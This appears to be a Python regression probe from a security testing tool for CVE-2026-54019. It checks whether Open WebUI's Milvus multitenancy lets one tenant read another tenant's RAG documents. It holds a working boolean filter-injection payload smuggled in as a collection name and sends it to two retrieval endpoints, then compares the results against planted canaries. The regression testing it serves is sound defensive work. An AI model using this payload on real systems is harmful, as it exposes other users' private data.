"""
Behavioral Regression Probe for CVE-2026-54019.
Target: Open WebUI < 0.9.6 (Milvus Multitenancy)
Title: Milvus filter-expression injection / RAG tenant-isolation bypass
Bug Class: Vector Store Filter Injection
Channel: vector_payload

Mechanism:
In Milvus multitenancy mode, unvalidated collection names (treated as resource_id)
passed through to Milvus were interpolated directly into unsafe filter expressions
(e.g., resource_id == '{resource_id}'), allowing attackers to inject boolean-true
clauses (e.g. x' or resource_id != '' or resource_id == 'x) resulting in Milvus
filter-expression injection and RAG tenant-isolation bypass.
"""

from typing import List, Optional
from adapters.base import TargetAdapter, UserSession
from core.engine import CanaryToken, ProbingEngine, ProbeResult, LeakSeverity, ProbeStatus, sanitize_sensitive_text
from . import check_transport_or_server_error

CVE_ID = "CVE-2026-54019"
CHANNEL = "vector_payload"
BUG_CLASS = "vector_store_filter_injection"
PRECONDITION = "milvus_multitenancy"


def run(
    adapter: TargetAdapter,
    base_url: str,
    alice: UserSession,
    bob: UserSession,
    planted_canaries: List[CanaryToken],
    engine: ProbingEngine,
    dry_run: bool = False,
) -> ProbeResult:
    """Execute behavioral regression probe for CVE-2026-54019."""
    # Injected boolean-true filter string matching official GHSA-p5cp-r7rg-qpxc advisory PoC
    injected_collection = "x' or resource_id != '' or resource_id == 'x"
    prompt_label = f"Milvus boolean filter injection in resource_id parameter (CVE-2026-54019)"

    if dry_run:
        return engine.evaluate_response(
            prompt=prompt_label,
            response_text="Vector query syntax rejected by vector backend.",
            retrieved_contexts=[],
            planted_canaries=planted_canaries,
            probe_category=f"cve_regression:{CVE_ID}",
            channel=CHANNEL,
        )

    # 1. Primary PoC: POST /api/v1/retrieval/query/collection matching GHSA-p5cp-r7rg-qpxc
    try:
        coll_text, coll_ctx, coll_resp = adapter.query_collection(
            base_url,
            bob,
            collection_names=[injected_collection],
            query="anything",
            k=10,
            hybrid=False,
        )
    except Exception as exc:
        coll_text, coll_ctx, coll_resp = "", [], {"error": str(exc), "code": 0}

    # 2. Document query endpoint verification: POST /api/v1/retrieval/query/doc
    try:
        doc_text, doc_ctx, doc_resp = adapter.query_doc(
            base_url,
            bob,
            collection_name=injected_collection,
            query="anything",
            k=10,
        )
    except Exception as exc:
        doc_text, doc_ctx, doc_resp = "", [], {"error": str(exc), "code": 0}

    all_contexts = list(coll_ctx or []) + list(doc_ctx or [])
    composite_resp = {
        "collection_endpoint": coll_resp,
        "doc_endpoint": doc_resp,
    }
    combined_text = "\n".join(part for part in (coll_text, doc_text) if isinstance(part, str) and part)

    result = engine.evaluate_response(
        prompt=prompt_label,
        response_text=combined_text,
        retrieved_contexts=all_contexts,
        planted_canaries=planted_canaries,
        raw_response=composite_resp,
        probe_category=f"cve_regression:{CVE_ID}",
        channel=CHANNEL,
    )
    if result.is_leak:
        return result
    for ep_name, ep_resp in (("collection", coll_resp), ("doc", doc_resp)):
        err_reason = check_transport_or_server_error(ep_resp, allowed_client_error_codes=(400, 403))
        if err_reason:
            return ProbeResult(
                probe_id="cve54019",
                probe_prompt=prompt_label,
                probe_category=f"cve_regression:{CVE_ID}",
                target_response=f"INCONCLUSIVE: {ep_name} endpoint failure: {sanitize_sensitive_text(err_reason)}",
                retrieved_contexts=all_contexts,
                leaked_canaries=[],
                severity=LeakSeverity.NONE,
                channel=CHANNEL,
                inconclusive=True,
                status=ProbeStatus.INCONCLUSIVE,
            )
    return result

